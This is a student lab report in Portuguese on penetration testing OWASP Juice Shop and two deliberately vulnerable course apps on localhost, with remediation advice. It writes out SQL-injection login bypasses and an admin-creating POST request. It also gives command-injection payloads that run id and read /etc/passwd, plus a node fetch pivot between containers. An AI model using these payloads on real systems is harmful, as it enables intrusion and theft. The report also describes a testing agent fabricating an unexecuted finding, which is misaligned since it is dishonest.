# Relatório de Execução, Evidências e Achados

*Segurança em Computação - 2026/2*

---

**Grupo:** 2026230171

**Integrantes:** Gabriel Garcia Tissianel

Matheus Freitas Couto

Murilo Antonio Spalenza

**Identificador do grupo (GROUP_ID):** 2026230171

---
## OWASP Juice Shop

### 1. Identificação e escopo

- **Sistemas e versões testados:** Utilizado a imagem baixada pelo docker compose que foi disponibilizado pelo professor.
- **Ambiente:** Pop!_OS 24.04 (baseado no Ubuntu 24.04), Docker local isolado em 127.0.0.1.
- **Ferramentas:** Firefox Developer Tools e terminal do Linux.
- **Agente de IA:** Não foi utilizado agente autônomo diretamente. Como o OWASP Juice Shop é uma aplicação conhecida, foi utilizado o **DeepSeek** (modelo via interface web, uso hospedado) apenas para consultar vulnerabilidades conhecidas e ajudar a montar alguns comandos. Telemetria: não aplicável (uso via interface web). Nenhum comando foi executado pela IA; toda exploração e validação foi manual.
- **Divisão do trabalho:** O Juice Shop foi explorado por Gabriel.

### 2. Execução dos testes (log de evidências)

| Data/hora | Sistema | Ação ou comando testado | Como | Resultado observado | Evidência (anexo) |
|---|---|---|---|---|---|
|22/11-17:45|OWASP Juice Shop (127.0.0.1:3000)|Envio de payload de SQLi (' or 1=1--) no campo e-mail em /rest/user/login via Firefox|Manual|HTTP 200 OK com retorno de autenticação sem senha válida|`anexos/JS-01-sqli-bypass.txt`|
|22/11-20:45|OWASP Juice Shop (127.0.0.1:3000)|Envio de payload com `<iframe>` (SoundCloud) no campo de busca na interface|Manual|DOM renderizou o `<iframe>` embutido na página|`anexos/JS-02-XSS-SearchBar.png`|
|22/11-21:37|OWASP Juice Shop (127.0.0.1:3000)|curl -i -X POST http://127.0.0.1:3000/api/Users com payload JSON incluindo "role":"admin"|Manual|HTTP 201 Created com usuário criado e atributo "role":"admin" refletido na resposta|`anexos/JS-03-POST-adminUser.txt`|

### 3. Quadro-resumo de achados

| ID | Sistema | Título | CWE / OWASP | Severidade | Como | Validado |
|---|---|---|---|---|---|---|
| JS-01 | Juice Shop |Bypass de autenticação via SQL Injection no login|CWE-89 / OWASP A05|Crítica|Manual|Sim|
| JS-02 | Juice Shop |DOM XSS via injeção de tag `<iframe>` na busca|CWE-79 / OWASP A05|Média|Manual|Sim|
| JS-03 | Juice Shop |Criação de usuário com perfil admin via POST em /api/Users|CWE-269 / OWASP A01|Crítica|Manual|Sim|

*Classifique cada achado em um desses quatro níveis, com uma justificativa curta (impacto e facilidade de exploração). Calcular o vetor e a nota CVSS 3.1 completos (calculadora do FIRST, first.org/cvss/calculator/3.1) é **opcional** e vale como bônus.*

### 4. Achados detalhados

#### [JS-01] — [Bypass de autenticação via SQL Injection no login]

| | |
|---|---|
| **Sistema / componente** |OWASP Juice Shop (127.0.0.1:3000), endpoint POST /rest/user/login (formulário de login).|
| **Classificação** |CWE-89 / OWASP A05|
| **Severidade** | Crítica. Justificativa: Permite autenticação indevida sem senha válida a partir de uma entrada simples no formulário de login.|
| **Descrição** |A aplicação concatena ou trata de forma insegura a entrada fornecida no campo de login na consulta de autenticação, permitindo alterar a lógica da condição SQL por meio de payload injetado.|
| **Passos de reprodução** |1. Acessar http://127.0.0.1:3000/#/login no navegador. 2. Inserir o payload de condição verdadeira/comentário no campo de e-mail e uma senha qualquer no campo de senha. 3. Enviar o formulário e inspecionar a requisição e resposta POST /rest/user/login na aba Rede.|
| **Evidência** |`anexos/JS-01-baseline.txt` (resposta 401 com senha inválida) e `anexos/JS-01-sqli-bypass.txt` (resposta 200 com token de autenticação).|
| **Impacto** | Um atacante com acesso à aplicação poderia autenticar-se indevidamente em uma conta sem conhecer a senha. |
| **Recomendação (opcional)** | Tratar a entrada do usuário estritamente como dado no backend e validar o fluxo em um ambiente de testes. |
| **Como foi encontrado** | Manual. Validado manualmente: sim |

#### [JS-02] — [DOM XSS via injeção de tag `<iframe>` na busca]

| | |
|---|---|
| **Sistema / componente** |OWASP Juice Shop (127.0.0.1:3000), componente de busca / manipulação de DOM no frontend.|
| **Classificação** |CWE-79 / OWASP A05|
| **Severidade** | Média. Justificativa: Permite injeção de elementos HTML/conteúdo externo no DOM via entrada controlada pelo usuário, exigindo interação de acesso/visualização da página com a entrada refletida.|
| **Descrição** |A aplicação insere no DOM uma entrada fornecida pelo usuário sem sanitização ou codificação adequada, permitindo a injeção de uma tag `<iframe>` que carrega conteúdo externo (player do SoundCloud) no contexto da página.|
| **Passos de reprodução** |1. Acessar http://127.0.0.1:3000 no navegador. 2. Inserir o payload <iframe ...> no campo de busca da aplicação e submeter. 3. Observar a renderização do player embutido no DOM da página.|
| **Evidência** |`anexos/JS-02-XSS-SearchBar.png`|
| **Impacto** | Um atacante poderia induzir um usuário a abrir um link/entrada maliciosa para injetar elementos arbitrários no DOM da aplicação no navegador da vítima, abrindo espaço para phishing/spoofing de interface ou encadeamento com outros ataques no contexto da sessão. |
| **Recomendação (opcional)** | Tratar entradas inseridas no DOM com contexto seguro (evitando inserção direta de HTML bruto não confiável). |
| **Como foi encontrado** | Manual. Validado manualmente: sim |

#### [JS-03] — [Criação de usuário com perfil admin via POST em /api/Users]

| | |
|---|---|
| **Sistema / componente** |OWASP Juice Shop (127.0.0.1:3000), endpoint POST /api/Users (cadastro/criação de usuários).|
| **Classificação** |CWE-269 / OWASP A01|
| **Severidade** | Crítica. Justificativa: Permite criar uma conta com perfil administrativo sem controle de autorização adequado, com exploração direta via requisição HTTP.|
| **Descrição** |O endpoint de criação de usuários aceita o atributo role enviado no corpo da requisição sem restringir adequadamente a atribuição de privilégios elevados durante o registro.|
| **Passos de reprodução** |1. Enviar uma requisição POST para http://127.0.0.1:3000/api/Users com o corpo contendo email, password, passwordRepeat e "role": "admin". 2. Inspecionar a resposta HTTP retornada e, se a conta for criada, testar a autenticação com as credenciais cadastradas.|
| **Evidência** |`anexos/JS-03-POST-adminUser.txt`|
| **Impacto** |Um atacante com acesso à aplicação poderia obter acesso administrativo criando uma conta privilegiada, comprometendo áreas e operações restritas do sistema.|
| **Recomendação (opcional)** | Ignorar ou validar rigorosamente campos sensíveis como role no servidor (forçando perfil padrão de usuário comum no cadastro) e exigir autorização administrativa explícita para alterações de privilégio. |
| **Como foi encontrado** | Manual. Validado manualmente: sim |

### 5. Uso do agente e das ferramentas

Como o OWASP Juice Shop é uma aplicação para treinar como explorar vulnerabilidades e possui uma documentação extensa sobre isso, resolvi não utilizar um agente de IA autônomo, foi utilizado apenas chat com IA (DeepSeek, via interface web) para ajuda com alguns comandos e vulnerabilidades mais conhecidas. Sobre as ferramentas tentei explorar mais injeções de código (SQL e XSS) no próprio navegador e na JS-03 utilizei o próprio terminal do Linux para dar um POST na API.

### 6. Conclusão

No Juice Shop, foram encontrados e validados três achados: bypass de autenticação por SQL Injection no login (JS-01), DOM XSS via injeção de <iframe> na busca (JS-02) e criação de usuário com perfil admin via POST em /api/Users (JS-03). Todos foram reproduzidos manualmente, com evidência de requisição/resposta e carimbo de data/hora. A principal limitação foi não ter usado o agente CAI nesta aplicação; o apoio de IA se limitou a consulta em chat para comandos e vulnerabilidades conhecidas.

---
## Aplicações do professor (SecNote e NetCheck)

### 1. Identificação e escopo

- **Sistemas e versões testados:** SecNote (`127.0.0.1:4000`) e NetCheck (`127.0.0.1:4001`), imagens construídas localmente pelo `docker compose` do kit do professor (`GROUP_ID=2026230171`).
- **Ambiente:** Windows 11 Pro + Docker Desktop (backend WSL2); containers isolados, portas publicadas **somente em `127.0.0.1`**. (Kernel observado durante o teste do NetCheck: `Linux ... microsoft-standard-WSL2 x86_64`.)
- **Ferramentas:** `curl` / `Invoke-RestMethod` (requisições HTTP manuais pela linha de comando) e o agente **CAI** (ver Seção 5).
- **Abordagem:** teste a partir do reconhecimento dos endpoints que cada API expõe. Foram testadas as vulnerabilidades comuns (injeção de SQL, injeção de comando de SO, controle de acesso quebrado), conforme vistas no material de aula, e cada hipótese foi confirmada por um sinal observável de fora e validada manualmente.
- **Agente de IA:** foi utilizado um assistente de IA para ajudar a montar as requisições, pois os comandos variam entre sistema operacional, e no caso de teste foi utilizado o PowerShell do Windows. Além disso, o agente **CAI** (Cybersecurity AI) foi executado com o modelo `qwen3:8b` via Ollama para testar as aplicações — detalhes e resultados na Seção 5.
- **Divisão do trabalho:** As aplicações do professor foram testadas por Mateus.

### 2. Execução dos testes (log de evidências)

| Data/hora | Sistema | Ação ou comando testado | Como | Resultado observado | Evidência (anexo) |
|---|---|---|---|---|---|
|26/11-20:22|SecNote (127.0.0.1:4000)|`GET /` — reconhecimento dos endpoints|Manual|API informa `POST /api/login` e `GET /api/notes (header x-user-id)`|`anexos/BB-00-recon.txt`|
|26/11-20:22|SecNote (127.0.0.1:4000)|`POST /api/login` com uma aspa `'` no username (teste comum de SQLi)|Manual|HTTP 500 vazando erro de sintaxe SQL (`unrecognized token`) → indica injeção|`anexos/SN-01-sqli-blackbox.txt`|
|26/11-20:22|SecNote (127.0.0.1:4000)|`POST /api/login` com `username = admin' --`|Manual|HTTP 200, autenticado como `admin` (id 3, role admin) sem senha|`anexos/SN-01-sqli-blackbox.txt`|
|26/11-20:22|SecNote (127.0.0.1:4000)|`GET /api/notes` iterando `x-user-id` 1 → 2 → 3 (sem login)|Manual|HTTP 200, lê notas de outros usuários; id 3 = nota do admin com `FLAG{...}`|`anexos/SN-02-idor-blackbox.txt`|
|26/11-20:22|NetCheck (127.0.0.1:4001)|`POST /api/ping` com `host = 127.0.0.1` (baseline)|Manual|HTTP 200, saída normal do `ping`|`anexos/NC-01-cmdinj-blackbox.txt`|
|26/11-20:22|NetCheck (127.0.0.1:4001)|`POST /api/ping` com `host = 127.0.0.1; echo INJETADO_OK` (teste de command injection)|Manual|O marcador `INJETADO_OK` aparece na saída → injeção confirmada|`anexos/NC-01-cmdinj-blackbox.txt`|
|26/11-20:22|NetCheck (127.0.0.1:4001)|`POST /api/ping` com `host = 127.0.0.1; id; whoami` e `; cat /etc/passwd`|Manual|`uid=0(root)`, `root`; dump completo de `/etc/passwd`|`anexos/NC-01-cmdinj-blackbox.txt`|
|26/11-20:22|NetCheck (127.0.0.1:4001)|Enumeração de endpoints comuns (`/api/status`, `/status`, `/health`, `/admin`...)|Manual|Só `/api/status` responde 200 (demais 404); expõe `internal_group_tag`|`anexos/NC-02-status-blackbox.txt`|
|27/11-21:37|NetCheck→SecNote (4001→4000)|Recon interno via RCE (`id`, `hostname -i`, `getent hosts secnote`, `which`) e pivô com `node -e fetch("http://secnote:4000/api/notes", {headers:{"x-user-id":"3"}})`|Manual (blackbox)|`secnote` resolve para `172.19.0.2`; só `node` disponível (sem curl/wget); resposta contém `FLAG{secnote_admin_sqli_ok_g${2026230171}}` (nota do admin, id 3)|`anexos/NC-03-pivot-netcheck-secnote.txt`|
|27/11-07:37|SecNote (127.0.0.1:4000)|Agente CAI dirigido: testar SQLi no `/api/login` e autenticar como admin|Agente (CAI)|Agente achou o payload `admin'--` e obteve HTTP 200 como admin (id 3)|`anexos/logs/` (sessão CAI)|
|27/11-07:40|NetCheck (127.0.0.1:4001)|Agente CAI dirigido: verificar execução de comando no `/api/ping`|Agente (CAI)|Agente usou `host "...; id"` e obteve `uid=0(root)` na resposta|`anexos/logs/` (sessão CAI)|
|27/11-07:4x|SecNote/NetCheck|Agente CAI autônomo: "descubra e explore vulnerabilidades"|Agente (CAI)|Não encontrou sozinho; sub-testou e alucinou achados (ver Seção 5)|`anexos/logs/` (sessão CAI)|

### 3. Quadro-resumo de achados

| ID | Sistema | Título | CWE / OWASP | Severidade | Como | Validado |
|---|---|---|---|---|---|---|
| SN-01 | SecNote | Bypass de autenticação via SQL Injection no login | CWE-89 / OWASP A03 | Crítica | Manual / Agente | Sim |
| SN-02 | SecNote | Leitura de notas de qualquer usuário sem autenticação (IDOR) | CWE-639 / CWE-862 / OWASP A01 | Alta | Manual | Sim |
| NC-01 | NetCheck | OS Command Injection no diagnóstico de rede (RCE como root) | CWE-78 / OWASP A03 | Crítica | Manual / Agente | Sim |
| NC-02 | NetCheck | Exposição de informação interna sem autenticação | CWE-200 / CWE-862 / OWASP A01 | Baixa | Manual | Sim |
| NC-03 | NetCheck→SecNote | Movimentação lateral: RCE (NC-01) usado para exfiltrar flag do SecNote via IDOR (SN-02) | CWE-78 + CWE-639 (encadeamento) / OWASP A03+A01 | Crítica | Manual | Sim |

### 4. Achados detalhados

#### [SN-01] — [Bypass de autenticação via SQL Injection no login]

| | |
|---|---|
| **Sistema / componente** | SecNote (127.0.0.1:4000), endpoint POST /api/login. |
| **Classificação** | CWE-89 (SQL Injection) / OWASP A03:2021 (Injection). |
| **Severidade** | Crítica. Justificativa: um payload simples no login autentica como administrador sem conhecer a senha, sem pré-condições. *(Vetor CVSS opcional, bônus: `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N` = 9.1.)* |
| **Descrição** | O login não trata a entrada do usuário como dado: ela altera a lógica da consulta SQL de autenticação. Enviar uma aspa simples (`'`) no campo `username` provoca um erro de sintaxe SQL que vaza na resposta (sinal de injeção); com `admin' --`, a aspa fecha o nome e o `--` comenta a verificação de senha, autenticando como admin. |
| **Passos de reprodução** | 1. Recon: `GET /` informa o endpoint `POST /api/login`. 2. Teste de SQLi: enviar `{"username":"'","password":"x"}` → **HTTP 500** com `{"error":"erro de banco de dados","detail":"unrecognized token..."}` (erro de SQL = injetável). 3. Bypass: enviar `{"username":"admin' --","password":"qualquer"}` → **HTTP 200**, `{"user":{"id":3,"username":"admin","role":"admin"}}`. |
| **Evidência** | `anexos/SN-01-sqli-blackbox.txt` (erro de SQL vazado + bypass como admin); `anexos/BB-00-recon.txt` (recon). 26/11 20:22. |
| **Impacto** | Autenticação indevida como administrador sem credenciais. O vazamento de erro de SQL ainda permitiria extrair dados do banco. |
| **Recomendação (opcional)** | Usar consultas parametrizadas / prepared statements e não devolver mensagens de erro de banco ao cliente. |
| **Como foi encontrado** | Manual, teste de vulnerabilidades comuns conforme material de aula. Também reproduzido pelo agente CAI (dirigido). Validado manualmente: sim |

#### [SN-02] — [Leitura de notas de qualquer usuário sem autenticação (IDOR)]

| | |
|---|---|
| **Sistema / componente** | SecNote (127.0.0.1:4000), endpoint GET /api/notes. |
| **Classificação** | CWE-639 / CWE-862 / OWASP A01:2021 (Broken Access Control). |
| **Severidade** | Alta. Justificativa: o endpoint não exige autenticação e seleciona as notas apenas pelo header `x-user-id`, controlado pelo cliente; trocar o número lê as notas privadas de qualquer usuário, inclusive do admin. |
| **Descrição** | O recon revelou que `GET /api/notes` usa o header `x-user-id`. Como não há verificação de sessão/autorização, iterar esse número expõe as notas de qualquer usuário — controle de acesso quebrado (referência direta a objeto insegura). |
| **Passos de reprodução** | 1. `GET /api/notes` com `x-user-id: 1` (sem login) → HTTP 200, notas do usuário 1. 2. Trocar para `x-user-id: 2` e `x-user-id: 3` → retorna as notas de cada um; o id 3 (admin) devolve a nota privada `FLAG{secnote_admin_sqli_ok_g${2026230171}}`. |
| **Evidência** | `anexos/SN-02-idor-blackbox.txt` (iteração de id 1→2→3 sem autenticação; 26/11 20:22). |
| **Impacto** | Vazamento de dados privados de qualquer usuário apenas iterando o `x-user-id`, sem credenciais. Encadeia com o SN-01, que confirma o admin como id 3. |
| **Recomendação (opcional)** | Autenticar a requisição e derivar o `owner_id` da identidade autenticada no servidor, nunca de um header do cliente. |
| **Como foi encontrado** | Manual, teste de vulnerabilidades comuns conforme material de aula. Validado manualmente: sim |

#### [NC-01] — [OS Command Injection no diagnóstico de rede (RCE como root)]

| | |
|---|---|
| **Sistema / componente** | NetCheck (127.0.0.1:4001), endpoint POST /api/ping. |
| **Classificação** | CWE-78 (OS Command Injection) / OWASP A03:2021 (Injection). |
| **Severidade** | Crítica. Justificativa: um metacaractere (`;`) no campo `host` permite rodar comandos arbitrários como `root` dentro do container, sem autenticação. *(Vetor CVSS opcional, bônus: `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` = 9.8.)* |
| **Descrição** | O endpoint faz um `ping` no `host` informado. Como a entrada não é tratada, um `;` encerra o `ping` e inicia outro comando. O teste confirmou isso por um marcador ecoado na resposta, e a exploração mostrou execução como root. |
| **Passos de reprodução** | 1. Recon/baseline: `{"host":"127.0.0.1"}` → saída normal do ping. 2. Teste de injeção: `{"host":"127.0.0.1; echo INJETADO_OK"}` → a resposta contém `INJETADO_OK` (o comando injetado rodou). 3. Exploração: `{"host":"127.0.0.1; id; whoami"}` → `uid=0(root) gid=0(root)`, `root`; `{"host":"127.0.0.1; cat /etc/passwd"}` → conteúdo completo de `/etc/passwd`. |
| **Evidência** | `anexos/NC-01-cmdinj-blackbox.txt` (marcador injetado, `id/whoami` como root e dump de `/etc/passwd`; 26/11 20:22). |
| **Impacto** | Execução de comandos arbitrários como `root` dentro do container: leitura/escrita de arquivos, exfiltração, pivô na rede do compose. Mantém-se no escopo do laboratório (shell do container, regra 5 do enunciado). |
| **Recomendação (opcional)** | Não passar entrada do usuário a um shell: usar `execFile('ping', [...args])` (sem shell) e validar `host` contra uma allowlist. |
| **Como foi encontrado** | Manual, teste de vulnerabilidades comuns conforme material de aula. Também reproduzido pelo agente CAI (dirigido). Validado manualmente: sim |

#### [NC-02] — [Exposição de informação interna sem autenticação]

| | |
|---|---|
| **Sistema / componente** | NetCheck (127.0.0.1:4001), endpoint GET /api/status. |
| **Classificação** | CWE-200 / CWE-862 / OWASP A01:2021 (Broken Access Control). |
| **Severidade** | Baixa. Justificativa: endpoint de diagnóstico sem controle de acesso expõe um identificador interno e uma nota de configuração; não há credenciais no retorno, impacto direto limitado. *(CVSS mecânico, se quiser: `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N` = 5.3.)* |
| **Descrição** | Por enumeração de nomes de endpoint comuns, descobriu-se `GET /api/status`, que responde sem autenticação com `internal_group_tag` e `config_note` — informação de uso interno. É uma falha distinta do NC-01, de outra categoria. |
| **Passos de reprodução** | 1. Enumerar endpoints comuns: `/api/status` → **200**, enquanto `/status`, `/health`, `/api/health`, `/admin`, `/api/debug` → 404. 2. `GET /api/status` → `{"internal_group_tag":"netcheck-internal-g${2026230171}","config_note":"modo de diagnostico habilitado para todos os hosts da rede interna"}`. |
| **Evidência** | `anexos/NC-02-status-blackbox.txt` (enumeração + resposta sem credencial; 26/11 20:22). |
| **Impacto** | Vazamento de metadados internos úteis em reconhecimento. Isolado, impacto baixo; em conjunto, ajuda a mapear o ambiente. |
| **Recomendação (opcional)** | Exigir autenticação/autorização em endpoints de diagnóstico e não expor identificadores internos. |
| **Como foi encontrado** | Manual, teste de vulnerabilidades comuns conforme material de aula. Validado manualmente: sim |

#### [NC-03] — [Movimentação lateral: RCE no NetCheck usado para exfiltrar flag do SecNote via IDOR]

| | |
|---|---|
| **Sistema / componente** | NetCheck (127.0.0.1:4001) → SecNote (127.0.0.1:4000), rede interna `lab-kit_default` do Compose. |
| **Classificação** | CWE-78 + CWE-639 (encadeamento NC-01 + SN-02) / OWASP A03:2021 + A01:2021. |
| **Severidade** | Crítica. Justificativa: o RCE no NetCheck (execução como `root`) permite requisições HTTP arbitrárias na rede interna, e o SecNote expõe notas de qualquer usuário sem autenticação; o encadeamento exfiltra a flag do admin de outro container sem nenhuma credencial. *(CVSS opcional, bônus: `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:H/A:N` = 9.6 — escopo alterado, pois o ataque cruza containers.)* |
| **Descrição** | O NetCheck, comprometido via command injection (NC-01), foi usado como pivô para alcançar o SecNote na rede `lab-kit_default`. Como o SecNote expõe `GET /api/notes` sem autenticação e seleciona por `x-user-id` (SN-02), o NetCheck leu a nota do admin (id 3) de outro container. Toda a descoberta foi blackbox, de dentro do container comprometido, sem uso de `docker inspect` como oráculo. |
| **Passos de reprodução** | 1. Confirmar RCE: `POST /api/ping` com `{"host":"127.0.0.1; id; hostname -i"}` → `uid=0(root) gid=0(root)`, IP `172.19.0.4`. 2. Descobrir o vizinho de dentro: `{"host":"127.0.0.1; getent hosts secnote"}` → `172.19.0.2  secnote`. 3. Ver cliente HTTP disponível: `{"host":"127.0.0.1; which curl wget node"}` → só `/usr/local/bin/node`. 4. Pivô: `{"host":"127.0.0.1; node -e \"fetch(\\\"http://secnote:4000/api/notes\\\",{headers:{\\\"x-user-id\\\":\\\"3\\\"}}).then(r=>r.text()).then(t=>console.log(t))\""}` → resposta contém a flag do admin. |
| **Evidência** | `anexos/NC-03-pivot-netcheck-secnote.txt` (4 requisições + resposta com a flag; 27/11 21:37). |
| **Impacto** | Prova que os containers compartilham a mesma rede bridge **sem segmentação**; um serviço comprometido vira pivô para os demais, e o dado sensível de um container (flag do admin do SecNote) é exfiltrado a partir de outro (NetCheck). Não é uma vulnerabilidade nova: é o **impacto combinado** de NC-01 + SN-02. Mantém-se no escopo do laboratório (shell do container, regra 5 do enunciado). |
| **Recomendação (opcional)** | Segmentar a rede do Compose (`internal: true`, redes separadas por serviço, políticas de rede entre containers), aplicar least privilege e corrigir as vulnerabilidades de base (NC-01 e SN-02). |
| **Como foi encontrado** | Manual, blackbox: descoberta de dentro do container comprometido via `id`/`hostname -i`/`getent hosts`/`which`/`node -e fetch(...)`; `docker inspect`/`docker exec` usados apenas para validação posterior. Validado manualmente: sim |

### 5. Uso do agente e das ferramentas

**Ferramentas manuais.**
- **Abordagem:** A partir do reconhecimento dos endpoints expostos por cada API, foram testadas as vulnerabilidades comuns (injeção de SQL, injeção de comando de SO e controle de acesso quebrado), conforme vistas no material de aula / OWASP Top 10. Cada hipótese foi confirmada por um sinal observável de fora: o erro de sintaxe SQL vazado (SN-01), um marcador de comando ecoado na resposta (NC-01), a leitura de notas alheias trocando o `x-user-id` (SN-02) e a resposta do endpoint enumerado (NC-02).
- **O que funcionou:** as requisições manuais com `curl`/`Invoke-RestMethod` permitiram reproduzir e **validar** cada achado com baseline (comportamento legítimo) e ataque lado a lado, com data/hora.
- **O que falhou / limites:** a enumeração de endpoints foi manual e limitada a nomes comuns; uma varredura mais ampla (wordlist) poderia revelar outros.
- **Falsos positivos / negativos:** nenhum achado foi aceito sem reprodução manual; não houve achado afirmado sem evidência.

**Agente de IA (CAI).** Também foi utilizado o agente **CAI (Cybersecurity AI)**, persona `web_pentester_agent`, com o modelo `qwen3:8b` via **Ollama**. O CAI depende de módulos Unix e não executa no Windows, então foi rodado no **WSL (Ubuntu)**; a instalação exigiu Python 3.12 e o ajuste de algumas dependências (pydantic/mcp/litellm) — já um indício prático da fragilidade de montar o agente.

- **Dirigido — funcionou.** Recebendo um objetivo específico (classe de vulnerabilidade + alvo, mas **sem** o payload pronto), o agente **encontrou e provou** as falhas sozinho: no SecNote, descobriu o payload `admin'--` e obteve `HTTP 200` autenticando como admin (`id 3, role admin`); no NetCheck, usou `host = "...; id"` e obteve `uid=0(root)` na resposta. Ambos coincidem com os achados manuais SN-01 e NC-01, com evidência real.
- **Autônomo — não achou sozinho.** Com objetivos abertos ("descubra e explore vulnerabilidades"), o agente **não chegou aos achados**: sub-testou (rodava um comando e desistia), errava no próprio comando (um loop em bash que o shell não expandia; login enviado sem `Content-Type`) e **alucinava** — chegou a reportar um "IDOR" com requisição/resposta que nunca executou e, em outra rodada, concluiu de forma convicta e **errada** que o login "não era vulnerável" (sendo ele trivialmente injetável).
- **Variância e desempenho:** o comportamento variou bastante entre execuções (ora fazia reconhecimento, ora pulava); as respostas por passo foram rápidas (poucos segundos na GPU).
- **Conclusão do uso do agente:** dirigido, o agente é um **acelerador sob supervisão** e produz evidência verificável; autônomo, é **não confiável** com um modelo pequeno. Confirmou-se a regra de ouro do enunciado — o que o agente afirma é hipótese —, e por isso **todo achado foi validado manualmente**.

### 6. Conclusão

Nas aplicações do professor, por teste das vulnerabilidades comuns vistas em aula, foram encontrados e validados cinco achados (mínimo exigido: dois): no SecNote, bypass de autenticação por SQL injection (SN-01, sinalizado por erro de SQL vazado) e leitura de notas de qualquer usuário sem autenticação (SN-02); no NetCheck, injeção de comando de SO com execução como root no container (NC-01) e exposição de informação interna sem autenticação (NC-02). Demonstrou-se o encadeamento NC-01 + SN-02 (NC-03): o RCE no NetCheck foi usado como pivô para, de dentro do container comprometido, alcançar o SecNote na rede e exfiltrar a flag do admin. Todos foram reproduzidos localmente, com evidência de requisição/resposta e carimbo de data/hora. O agente de IA (CAI), quando dirigido, reproduziu de forma independente os achados SN-01 e NC-01; de forma autônoma, não os encontrou — reforçando a necessidade de validação manual. As principais limitações foram a enumeração manual de endpoints e a baixa confiabilidade do agente em tarefas autônomas.